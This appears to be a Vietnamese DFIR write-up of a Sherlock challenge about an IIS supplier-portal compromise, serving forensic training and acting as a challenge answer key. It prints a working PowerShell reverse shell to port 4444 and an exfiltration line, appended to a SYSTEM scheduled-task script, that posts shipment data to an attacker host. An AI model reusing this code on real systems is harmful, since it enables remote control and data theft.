![image](https://hackmd.io/_uploads/SJVnsa3l7l.png)
Rookline Freight là một công ty vận tải tại Gdańsk (Ba Lan). Họ vận hành **Supplier Portal** để đối tác tra cứu lô hàng. Ngoài giờ làm việc, hệ thống ghi nhận các request bất thường tới portal. Sau đó dữ liệu manifest lô hàng xuất hiện ở nơi không được phép
# AfterHours
## Sherlock info
Name |AfterHours
|-|-|
Difficulty| Easy
Category | DFIR|
## Note from Scenario
Attacker đánh vào IIS theo hai bước, dùng hai IP khác nhau:
1. **Recon / leak (`172.16.176.66`)**: khai thác **IIS2Bleed (CVE-2026-145705)**. Gửi request HTTP khiến `HTTP.sys` đọc tràn bộ nhớ và trả về nội dung `web.config`, file vốn bị IIS chặn tải trực tiếp
2. **RCE (`172.16.176.207`)**: khai thác **NemesIIS (CVE-2026-142748)**. Đi qua path traversal tới `default.aspx` của ASP.NET Web Admin trong `WinSxS` để inject code VB.NET, từ đó có webshell, rồi mở reverse shell PowerShell về cổng `4444`

Từ shell với quyền `IIS APPPOOL\SupplierPortal`, attacker đọc cấu hình và truy vấn DB. Attacker cũng phát hiện script `manifest-health.ps1` do scheduled task chạy dưới **SYSTEM**, mà app pool lại có quyền **Modify** trên script này. Attacker nối thêm mã exfil vào cuối script. Mỗi 5 phút, task gửi file `dispatch-manifest.csv` về `172.16.176.207:8088/api/v1/dispatch`
## Artifacts
```
AfterHours/
├── capture.pcapng
└── web01-kape/
    ├── collection-window.json        # Host WEB-01, 2026-12-11 09:36:52 → 09:53:23 UTC
    ├── IISLogs/iis-w3c-window.log    # IIS W3C log
    ├── EventLogs/*.evtx              # Có Sysmon, PowerShell, TaskScheduler, Security...
    └── C/
        ├── inetpub/wwwroot/SupplierPortal/   # source web + web.config
        ├── ProgramData/Rookline/Dispatch/    # Exports / Jobs / Reports
        └── Windows/System32/Tasks/           # Scheduled Task (XML)
```
## Tools use
- Wireshark 
- Event Viewer
- CyberChef 
- Chatgpt

>### Comment
> Attack chain ngắn và rõ ràng. Điểm hay của bài là cả hai lỗ hổng đều **"im lặng" trong IIS log**: IIS2Bleed chỉ hiện `200`, còn NemesIIS chỉ hiện một URI dài. Phải đối chiếu với pcap mới khẳng định được là khai thác thành công. 

# Question
1. What source IP address sent the earliest malicious requests to the portal?
2. Which CVE matches the behavior observed in the first set of malicious requests?
3. What is the full path of the dispatch export directory listed in the exposed configuration?
4. What source IP address sent the later malicious requests to the portal?
5. Which CVE was exploited in the later requests to the portal?
6. Which executable opened the reverse shell connection from WEB-01?
7. What destination TCP port carried the reverse shell?
8. How many shipment records did the intruder's database query return?
9. What URI path did WEB-01 send the CSV data to?
10. What is the full Task Scheduler path of the task that runs the modified script? Include its folder and task name.
11. Under which account does that scheduled task run?
12. What is the full path of the file the modified script uses to record a successful transfer?
# Analysis
Nhìn vào [Artifacts](#Artifacts5) thì thấy ngay máy nạn nhân là **Windows chạy IIS** host một web ASP.NET. Ta có hai nguồn bằng chứng, mỗi nguồn trả lời một loại câu hỏi:

| Nguồn | Trả lời được gì |
|-|-|
| IIS log | *Ai* gửi request *gì*, có bao nhiêu nhóm tấn công |
| PCAP | *Nội dung* request/response: dữ liệu bị lộ, lệnh shell, dữ liệu exfil |

Đây là Sherlock mô phỏng đợt tấn công **NemesIIS** gần đây. Có thể tham khảo blog [Microsoft IIS / ASP.NET "NemesIIS" RCE (CVE-2026-142748)](https://www.hackthebox.com/blog/cve-2026-142748-nemesiis-vulnerability) của HackTheBox để nắm IOC trước khi đọc log. Ngoài Sherlock, HTB còn có cả Machine để thực hành lỗ hổng này
## 1. IIS access log
File `IISLogs/iis-w3c-window.log` gom theo `c-ip` thì thấy ba nguồn:

| IP | Đặc điểm | Đánh giá |
|-|-|-|
| `172.16.176.30` | Edge, `tracking.aspx?ref=RK-...`, `health.aspx`, `report.aspx` đều đặn mỗi 1–2 phút | Người dùng / monitor hợp lệ |
| `172.16.176.66` | Firefox/Linux, cổng **443**, request `WEB~1.CON`, `web.config`, `index.html` | **Nhóm độc hại #1** |
| `172.16.176.207` | Không có `User-Agent`, URI chứa **code VB.NET** và path traversal tới `WinSxS` | **Nhóm độc hại #2** |

**Nhóm #1 (`172.16.176.66`)**: đối chiếu với blog thì đây là dấu hiệu khai thác **IIS2Bleed (CVE-2026-145705)**:
![image](https://hackmd.io/_uploads/r1r5LnhgQg.png)

Attacker dò tên file (`/WEB~1.CON`, `/WEB~2.CON`) rồi gọi thẳng `/web.config`. Cả ba đều nhận **404**
![image](https://hackmd.io/_uploads/B1cOD2hl7x.png)

`index.html` dài đúng **9101 byte** khá hợp lệ và được attacker tăng dần để chỉnh lượng dữ liệu đọc tràn. IIS log chỉ ghi `200`, nên không thể kết luận gì nếu chỉ dựa vào log

**Nhóm #2 (`172.16.176.207`)**: request không có `User-Agent`, URI chứa mã VB.NET (`Shared Sub New`, `Diagnostics.ProcessStartInfo("cmd.exe", ... Request.Headers("X-C0"))`) và path traversal `.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_.../default.aspx`. Đây là dấu hiệu khai thác **NemesIIS (CVE-2026-142748)**:
![image](https://hackmd.io/_uploads/HyJL_h2eml.png)
![image](https://hackmd.io/_uploads/r1XXdn2g7e.png)

Như blog đã nêu, status `200/404/500` không khẳng định được khai thác thành công hay thất bại. Ta phải kiểm tra response thực tế trong pcap và hành vi trên host
## 2. PCAP: xác nhận IIS2Bleed làm lộ web.config
Bắt đầu bằng `Statistics → Conversations → TCP` để có bức tranh tổng thể. Các cổng lạ `4444` và `8088` nổi lên ngay giữa traffic bình thường (80, 443, 88, 389, 445)

Traffic của `.66` đi trên 443, nhưng pcap có sẵn key nên Wireshark giải mã được:
```
ip.addr == 172.16.176.66
```

```
--<boundary>
Content-Range: bytes 3072-9100/9101      <-- part 1: hợp lệ, nội dung index.html
...
--<boundary>
Content-Range: bytes 3072-3070/9101      <-- part 2: độ dài ÂM, HTTP.sys đọc tràn bộ nhớ
...index.html... trang 404 còn sót... \0\0\0
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <appSettings>
    <add key="DispatchExportRoot" value="C:\ProgramData\Rookline\Dispatch\Exports" />
  </appSettings>
  <connectionStrings>
    <add name="Dispatch" connectionString="Data Source=.\SQLEXPRESS;Initial Catalog=RooklineDispatch;Integrated Security=True;..." />
  </connectionStrings>
  <system.w        <-- bị cắt
```
![image](https://hackmd.io/_uploads/Hk9Wi32xQg.png)
## 3. PCAP: xác nhận NemesIIS RCE thành công
```
ip.src == 172.16.176.207 && tcp.dstport == 80
```
Follow → HTTP Stream. Webshell trả kết quả qua header response:
![image](https://hackmd.io/_uploads/S1Swa3hlml.png)

Stream trả về đúng chuỗi được `echo`, nên `cmd.exe` thực sự chạy. Output của có định dạng **CLIXML**, là thứ chỉ PowerShell sinh ra. Decode `-EncodedCommand`
```powershell
$c=New-Object Net.Sockets.TcpClient('172.16.176.207',4444);$s=$c.GetStream();
$b=New-Object byte[] 8192;
while(($n=$s.Read($b,0,$b.Length)) -gt 0){
  $cmd=[Text.Encoding]::UTF8.GetString($b,0,$n).Trim(); if($cmd -eq 'exit'){break};
  try{$out=(Invoke-Expression $cmd 2>&1 | Out-String)}catch{$out=($_ | Out-String)};
  $r=[Text.Encoding]::UTF8.GetBytes($out+'__END__'+"`n"); $s.Write($r,0,$r.Length)
};$c.Close()
```
![image](https://hackmd.io/_uploads/H1KKpnheXl.png)

Đây là một **reverse shell PowerShell**. Webshell gọi `p.WaitForExit()`, nên request chỉ được trả về khi shell `exit` lúc `09:46:19`
## 4. Sysmon: dựng process tree
Mở `Microsoft-Windows-Sysmon%4Operational.evtx` filer **Event ID 1** có `ParentImage` là `w3wp.exe`, cùng **Event ID 3**:
```
09:41:08  vbc.exe         parent w3wp.exe   user IIS APPPOOL\SupplierPortal   -> biên dịch App_Web_default.aspx.*.dll
09:41:09  cmd.exe         parent w3wp.exe   CMD: "cmd.exe" /c echo NEMESIS_OK
09:41:09  cmd.exe (4140)  parent w3wp.exe   CMD: "cmd.exe" /c powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand JABj...
09:41:09  powershell.exe (1144)  parent cmd.exe (4140)  user IIS APPPOOL\SupplierPortal
[EID 3] 09:41:20  C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe (1144)  172.16.176.10:49711 -> 172.16.176.207:4444
09:41:21  whoami.exe      parent powershell.exe (1144)
09:41:26  HOSTNAME.EXE    parent powershell.exe (1144)
```
Chuỗi tiến trình là `w3wp.exe → vbc.exe` (biên dịch payload), rồi `w3wp.exe → cmd.exe → powershell.exe`
## 5. Reverse shell: attacker đã làm gì
Shell không mã hoá, nên follow stream là đọc được toàn bộ phiên:
```
tcp.port == 4444 
```
**a. Recon**: `whoami` → `iis apppool\supplierportal`, `hostname` → `WEB-01`, liệt kê `C:\` và thư mục web.

**b. Đọc lại cấu hình**: `Select-String 'DispatchExportRoot|connectionString'` trên `web.config`. Connection string dùng `Integrated Security=True`, tức chính app pool identity có quyền vào DB.

**c. Truy vấn DB**:
```powershell
$db=New-Object System.Data.SqlClient.SqlConnection('Data Source=.\SQLEXPRESS;Initial Catalog=RooklineDispatch;Integrated Security=True');
$db.Open();$q=$db.CreateCommand();$q.CommandText='SELECT COUNT(*) FROM dbo.Shipments';$q.ExecuteScalar();$db.Close()
```
Kết quả trả về là `120`:
![image](https://hackmd.io/_uploads/ry-yFMahlme.png)
**d. Tìm dữ liệu và điểm leo thang**: attacker liệt kê `Dispatch\Exports`. Sau đó attacker vào `Dispatch\Jobs`, đọc `manifest-health.ps1` rồi kiểm tra ACL:
```
IdentityReference             FileSystemRights
IIS APPPOOL\SupplierPortal    Modify, Synchronize
```
Đây là lỗi cấu hình: tài khoản app pool quyền thấp lại **ghi được** vào script mà một task quyền cao thực thi

**e. Sửa script**: dùng `Add-Content` nối thêm một dòng vào cuối `manifest-health.ps1` rồi `exit`
## 6. Scheduled Task: persistence chạy dưới SYSTEM
Script được chạy bởi scheduled task, nên ta tìm trong `C\Windows\System32\Tasks\`. Ngoài các task của Microsoft và Edge, chỉ còn task `Rookline\Dispatch\Manifest Health`:
![image](https://hackmd.io/_uploads/Sy-I8a2l7e.png)
![image](https://hackmd.io/_uploads/Hym58pnlmg.png)
```xml
<URI>\Rookline\Dispatch\Manifest Health</URI>
<TimeTrigger><Repetition><Interval>PT5M</Interval>...</Repetition></TimeTrigger>
<Principal id="Author">
  <UserId>S-1-5-18</UserId>
  <RunLevel>HighestAvailable</RunLevel>
</Principal>
<Exec>
  <Command>powershell.exe</Command>
  <Arguments>-NoProfile -ExecutionPolicy Bypass -File "C:\ProgramData\Rookline\Dispatch\Jobs\manifest-health.ps1"</Arguments>
</Exec>
```
![image](https://hackmd.io/_uploads/BkW0862gXe.png)

Task chạy mỗi 5 phút. `S-1-5-18` là well-known SID của **System**, và Sysmon cũng ghi các tiến trình `powershell.exe` của task với `user NT AUTHORITY\SYSTEM`.

Nội dung `manifest-health.ps1` trong KAPE, với dòng cuối là phần bị chèn:
![image](https://hackmd.io/_uploads/SyPrva2eQg.png)
```powershell
# Rookline dispatch export health summary. Runs as the scheduled maintenance task.
$ErrorActionPreference = 'Stop'
$root = 'C:\ProgramData\Rookline\Dispatch'
$manifest = Join-Path $root 'Exports\dispatch-manifest.csv'
$out = Join-Path $root 'Reports\manifest-health.json'
$summary = [ordered]@{
    generatedUtc = (Get-Date).ToUniversalTime().ToString('o')
    manifestSha256 = (Get-FileHash -LiteralPath $manifest -Algorithm SHA256).Hash
    shipmentRows = @((Import-Csv -LiteralPath $manifest)).Count
}
$summary | ConvertTo-Json -Compress | Set-Content -LiteralPath $out -Encoding UTF8
$state=Join-Path $root "Reports\manifest-sync.state"; if((Test-Path $state) -and ((Get-Content $state -Raw).Trim() -eq $summary.manifestSha256)){ return }; try { $r=Invoke-WebRequest -UseBasicParsing -Uri "http://172.16.176.207:8088/api/v1/dispatch" -Method Post -ContentType "text/csv" -Body ([IO.File]::ReadAllBytes($manifest)); if($r.StatusCode -eq 200){ Set-Content -LiteralPath $state -Value $summary.manifestSha256 -Encoding ASCII } } catch { }
```
Phần gốc của script vẫn giữ nguyên chức năng là tóm tắt tình trạng file export. Dòng được chèn thêm:
1. Nếu file state đã tồn tại và chứa đúng hash hiện tại của manifest thì `return`, không gửi lại
2. Nếu chưa, POST toàn bộ `dispatch-manifest.csv` tới server của attacker

![image](https://hackmd.io/_uploads/rkRzNp3eXg.png)
––––––––––––––––––––– Kết thúc Sherlock! –––––––––––––––––––––
![image](https://hackmd.io/_uploads/H1zSkRhg7x.png)
